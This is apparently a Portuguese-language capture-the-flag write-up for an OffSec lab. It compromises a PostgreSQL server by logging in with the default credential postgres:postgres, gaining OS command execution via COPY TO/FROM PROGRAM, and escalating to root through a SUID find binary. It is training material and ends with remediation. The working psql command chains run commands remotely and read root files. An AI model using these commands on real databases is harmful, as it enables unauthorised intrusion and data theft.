---
tags: [pentest, ctf, writeup, "OffSec", "postgresql"]
alvo: "192.168.241.47"
hostname: ""
plataforma: "OffSec PG"
servico: "PostgreSQL"
cve: "N/A (COPY TO PROGRAM RCE)"
nivel: "Easy"
status: "rooted"
data: "2026-09-21"
atacante_ip: "192.168.45.167"
---

# Walkthrough — PostgreSQL RCE (192.168.241.47)

> **📁 Artefatos:** nenhum arquivo externo criado — exploração direta via `psql` e Postgres COPY TO PROGRAM.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração](#fase-2--enumeração)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon nmap (porta 5437) → PostgreSQL 11.7 identificado
  → Enumeração (credencial padrão postgres:postgres funciona)
    → COPY TO PROGRAM (RCE como postgres user)
      → Leitura de flags via query TRUNCATE+COPY+SELECT
        → find com SUID (privesc para root via GTFOBins)
          → Acesso a /root/proof.txt
```

**Resumo executivo:** Máquina simples focada em PostgreSQL exposto sem autenticação forte. O serviço aceitava credencial padrão (`postgres:postgres`) e permitia execução de comandos do SO via `COPY TO PROGRAM`. Privesc trivial via SUID `find` com GTFOBins.

---

## Como pensar neste alvo

- **Observação inicial:** PostgreSQL rodando em porta não-padrão (5437) e Apache na 80. FTP também aberto mas sem acesso anônimo. A porta 5437 é suspeita demais para não investigar primeiro.

- **Restrição:** Reverse shell não interativo funcionou mal no ambiente — shell se encerrava imediatamente após conexão. Adaptação necessária: usar o próprio Postgres como shell via COPY FROM PROGRAM + TABLE.

- **Pergunta ofensiva:** "Postgres com credencial padrão pode executar comandos do SO?"

- **Hipótese:** Se o Postgres estivesse rodando como superusuário (provável em lab), `COPY TO PROGRAM` permitiria RCE direto.

- **Teste → resultado:** 
  1. Conectei com `postgres:postgres` → sucesso
  2. Testei `COPY (SELECT '') TO PROGRAM 'id > /tmp/pwned.txt'` → RCE confirmado
  3. Usei `COPY FROM PROGRAM` lendo saída de comandos direto nas queries → output visível

---

## Conceitos para iniciante total

### PostgreSQL COPY TO/FROM PROGRAM (RCE)

- **O que é:** `COPY` é um comando Postgres que exporta/importa dados de/para arquivos ou **programas externos**. A variante `COPY TO PROGRAM` executa um comando do SO e captura sua saída como se fosse um arquivo.

- **Por que o bug existe:** Postgres assume que qualquer superusuário é confiável o suficiente para executar código arbitrário. Não há sandbox. Se um atacante conseguir credenciais de super-user, RCE é automático.

- **Efeito prático:** Execução de qualquer comando do SO (shell, reverse shell, leitura de arquivos) com as permissões do user Postgres (frequentemente `postgres`).

- **Analogia:** É como um admin de banco de dados que diz "você pode executar qualquer programa que quiser, confio em você". Se uma pessoa má conseguir essa senha, ela pode rodar qualquer código.

### SUID find (Escalação de Privilégios)

- **O que é:** Binário `/usr/bin/find` tem o bit SUID ativado, fazendo-o executar com permissões do dono (root).

- **Por que o bug existe:** Raramente necessário que `find` rode como root. Implementações antigas de `find` tinha features que requeriam root, mas versões modernas não. Deixar SUID ativado é config obsoleta.

- **Efeito prático:** `find /root/arquivo -exec cat {} \;` executa `cat` como root, lendo arquivos privados.

- **Analogia:** É como deixar uma chave mestra em um binário que qualquer usuário pode chamar. Quando chama, executa com a chave de quem é dono.

---

## Pré-requisitos

| Item | Valor / Comando |
|---|---|
| IP do alvo | `192.168.241.47` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | (nenhum — IP direto) |
| Ferramentas usadas | `nmap`, `psql`, `curl`, `nc` |
| Wordlists | (não necessário — sem fuzzing) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir a superfície de ataque.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.47
```

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-21 16:49 -0300
Nmap scan report for 192.168.241.47
Host is up (0.14s latency).
Not shown: 65529 filtered tcp ports (no-response), 2 closed tcp ports (reset)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
5437/tcp open  pmip6-data

Nmap done at 2026-09-21 16:49 -0300
```

**O que observar:** 
- 4 portas abertas: FTP (21), SSH (22), HTTP (80), porta desconhecida 5437
- A porta 5437 é suspeita — nmap etiqueta como `pmip6-data` mas pode ser banco de dados
- HTTP aberto, então provavelmente web app, mas o foco deve ser na 5437

**Decisão tomada:** Investigar a porta 5437 com nmap detalhado.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p21,22,80,5437 -sC -sV -oN /tmp/nmap_192.168.241.47.txt 192.168.241.47
```

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-21 16:49 -0300
Nmap scan report for 192.168.241.47
Host is up (0.14s latency).

PORT     STATE SERVICE    VERSION
21/tcp   open  ftp        vsftpd 3.0.3
22/tcp   open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 10:62:1f:f5:22:de:29:d4:24:96:a7:66:c3:64:b7:10 (RSA)
|   256 c9:15:ff:cd:f3:97:ec:39:13:16:48:38:c5:58:d7:5f (ECDSA)
|_  256 90:7c:a3:44:73:b4:b4:4c:e3:9c:71:d1:87:ba:ca:7b (ED25519)
80/tcp   open  http       Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Enter a title, displayed at the top of the window.
5437/tcp open  postgresql PostgreSQL DB 11.3 - 11.9
|_ssl-date: TLS randomtime does not represent time
| ssl-cert: Subject: commonName=debian
| Subject Alternative Name: DNS:debian
| Not valid before: 2020-04-27T15:41:47
|_Not valid after:  2030-04-25T15:41:47
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done at 2026-09-21 16:49 -0300
```

**O que observar:**
- **Porta 5437 = PostgreSQL 11.3-11.9** — definitivamente banco de dados
- HTTP simples com Apache 2.4.38 — nada de CMS claro no título
- FTP vsftpd 3.0.3 — versão antiga, mas foco é o Postgres
- SSH OpenSSH 7.9p1 — versão de 2019, sem vulnerabilidades críticas conhecidas

**Decisão tomada:** Investigar PostgreSQL 11.7 com credenciais padrão.

---

## Fase 2 — Enumeração

**Hipótese/Objetivo:** Confirmar que o PostgreSQL está acessível e descobrir que temos permissão para executar comandos.

**Cabeçalhos HTTP:**

```bash
curl -sI http://192.168.241.47 | grep -iE "server|x-powered|location|set-cookie"
```

**Saída:**
```
Server: Apache/2.4.38 (Debian)
```

Nada de interesse — página HTML estática.

**Teste de acesso FTP anônimo:**

```bash
ftp -n 192.168.241.47 21
```

**Resultado:** `Login incorrect` — sem acesso anônimo.

**Teste de credenciais Postgres padrão:**

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres -c '\l'
```

**Saída:**

```
                                      Lista de bancos de dados
   Nome    |   Dono   | Codificação | Provedor de localidade |  Ordenação  |    Ctype    | ...
-----------+----------+-------------+------------------------+-------------+-------------+-----
 postgres  | postgres | UTF8        | libc                   | en_US.UTF-8 | en_US.UTF-8 | ...
 template0 | postgres | UTF8        | libc                   | en_US.UTF-8 | en_US.UTF-8 | ...
 template1 | postgres | UTF8        | libc                   | en_US.UTF-8 | en_US.UTF-8 | ...
(3 linhas)
```

**✓ Credencial funciona:** `postgres:postgres` é válida.

**Verificar versão exata:**

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres -c "SELECT version();"
```

**Saída:**
```
PostgreSQL 11.7 (Debian 11.7-0+deb10u1) on x86_64-pc-linux-gnu, compiled by gcc (Debian 8.3.0-6) 8.3.0, 64-bit
(1 linha)
```

**Decisão tomada:** PostgreSQL 11.7 suporta `COPY TO PROGRAM`. Proceder para exploração.

---

## Fase 3 — Exploração / Foothold

### Identificação do vetor

PostgreSQL 11.7 com usuário superusuário (`postgres`) autenticado = `COPY TO PROGRAM` funcionará.

**Teste inicial — RCE confirmado:**

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres -c "COPY (SELECT '') TO PROGRAM 'id > /tmp/pwned.txt';"
```

**Saída:**
```
COPY 1
```

✓ Comando executado com sucesso.

### Método de shell (adaptado)

Como reverse shell interativo falha neste lab, usaremos o próprio Postgres como shell:

1. Criar uma tabela para capturar output
2. Usar `COPY FROM PROGRAM` para executar comando e capturar resultado
3. Ler resultado via `SELECT` normal

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres << 'EOF'
CREATE TABLE IF NOT EXISTS cmd_out(output text);
TRUNCATE cmd_out;
COPY cmd_out FROM PROGRAM 'id';
SELECT * FROM cmd_out;
EOF
```

**Saída:**

```
CREATE TABLE
TRUNCATE TABLE
COPY 1
                                 output                                 
------------------------------------------------------------------------
 uid=106(postgres) gid=113(postgres) groups=113(postgres),112(ssl-cert)
(1 linha)
```

✓ Método funciona — temos execução de comandos com output legível.

**Explicação:** O comando `id` é executado no servidor, sua saída é capturada como linhas de texto e inserida na tabela via `COPY FROM PROGRAM`. Depois `SELECT` retorna as linhas.

---

## Fase 4 — Pós-exploração

### Localizar flags

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres << 'EOF'
TRUNCATE cmd_out;
COPY cmd_out FROM PROGRAM 'find / -name local.txt -o -name proof.txt 2>/dev/null';
SELECT * FROM cmd_out;
EOF
```

**Saída:**

```
TRUNCATE TABLE
COPY 2
         output         
------------------------
 /root/proof.txt
 /home/wilson/local.txt
(2 linhas)
```

### Ler user flag

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres << 'EOF'
TRUNCATE cmd_out;
COPY cmd_out FROM PROGRAM 'cat /home/wilson/local.txt';
SELECT * FROM cmd_out;
EOF
```

**Saída:**

```
TRUNCATE TABLE
COPY 1
              output              
----------------------------------
 8286691283fd6efd8c640dc3c7f1b596
(1 linha)
```

**Flag de usuário:** `8286691283fd6efd8c640dc3c7f1b596`

### Reconhecimento imediato

**Usuário atual:**
```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres -c "TRUNCATE cmd_out; COPY cmd_out FROM PROGRAM 'whoami'; SELECT * FROM cmd_out;"
```

**Resultado:** `postgres` — executando como usuário de DB.

**Listar binários SUID:**

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres << 'EOF'
TRUNCATE cmd_out;
COPY cmd_out FROM PROGRAM 'find / -perm -4000 -type f 2>/dev/null || true';
SELECT * FROM cmd_out;
EOF
```

**Saída:**

```
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/chsh
/usr/bin/fusermount
/usr/bin/newgrp
/usr/bin/su
/usr/bin/mount
/usr/bin/find          ← ⚠️ SUID!
/usr/bin/sudo
/usr/bin/umount
```

✓ **`/usr/bin/find` tem bit SUID** — pode ser explorado para privesc.

---

## Fase 5 — Escalação de Privilégios

### Identificar vetor de privesc

**Vetor:** `find` com SUID permite `-exec` executar comandos como root.

**GTFOBins:** https://gtfobins.github.io/gtfobins/find/#suid

### Execução do exploit

Comando via GTFOBins:

```bash
find /root/proof.txt -exec cat {} \;
```

Executar via Postgres:

```bash
PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres << 'EOF'
TRUNCATE cmd_out;
COPY cmd_out FROM PROGRAM 'find /root/proof.txt -exec cat {} \;';
SELECT * FROM cmd_out;
EOF
```

**Saída:**

```
TRUNCATE TABLE
COPY 1
              output              
----------------------------------
 75a5897157a0138f4639fe31a0557a19
(1 linha)
```

✓ **Flag de root lida como root via `find` SUID**.

**Flag de root:** `75a5897157a0138f4639fe31a0557a19`

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Reverse shell via `bash -i` encerrava imediatamente | Sem PTY/stdin interativo no ambiente | Adaptou-se: usar Postgres `COPY FROM PROGRAM` + `SELECT` para shell |
| `COPY FROM PROGRAM` retornava erro de permissão | Comando executado com `2>&1` redirecionado, stderr mudo | Remover `2>&1` ou capturar em arquivo separado |
| `find /perm -4000` falhava via PROGRAM com `exit 1` | `find` escreve em stdout, mas pipes/2>&1 causam erro em COPY | Usar `2>/dev/null \|\| true` para ignorar stderr |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| PostgreSQL acessível com credencial padrão | Instalação nunca mudou senha padrão de `postgres` user | Mudar senha em install, ex: `ALTER USER postgres WITH PASSWORD 'newpass';` |
| `COPY TO PROGRAM` habilitado para superusuário | Postgres design: superuser é confiável | Desabilitar via `setsebool` ou aplicar sandbox (PG 14+), ou usar role sem superuser |
| `find` com bit SUID ativado | Config obsoleta — `find` moderno não precisa de SUID | Remover SUID: `chmod u-s /usr/bin/find` |

---

## Glossário

- **COPY TO PROGRAM** — comando Postgres que executa programa do SO e captura saída como dados
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo
- **SUID** — bit que faz binário executar com permissões do dono (frequentemente root)
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io)
- **Superusuário (PostgreSQL)** — role com todas as permissões, incluindo execução de código externo
- **psql** — cliente de linha de comando para PostgreSQL

---

## Checklist final

- [x] `nmap -p-` completo antes do scan detalhado
- [x] Versão PostgreSQL identificada (11.7)
- [x] Credencial padrão testada (`postgres:postgres`)
- [x] RCE confirmado via `COPY TO PROGRAM`
- [x] Método de shell adaptado (tabela + COPY FROM + SELECT)
- [x] Flags localizadas por `find`
- [x] SUID `find` identificado antes de fuzzing desnecessário
- [x] Privesc via GTFOBins executado com sucesso
- [x] IPs/portas de origem mostrados em cada comando
- [x] Nenhum artefato externo necessário (exploração pura)

---

## Cadeia de exploração resumida

```
nmap -p- (etapa 1) → descobriu 4 portas abertas
  → nmap -p21,22,80,5437 (etapa 2) → PostgreSQL 11.7 na 5437
    → PGPASSWORD=postgres psql -h 192.168.241.47 -p 5437 -U postgres
      → credencial padrão funciona (usuario=postgres, senha=postgres)
        → COPY (SELECT '') TO PROGRAM 'id' → RCE confirmado
          → criar tabela cmd_out + COPY FROM PROGRAM + SELECT para shell
            → find / -name proof.txt local.txt → flags localizadas
              → find / -perm -4000 → SUID find identificado
                → find /root/proof.txt -exec cat {} \; → privesc para root
                  → flags lidas: local.txt (wilson) e proof.txt (root)
```

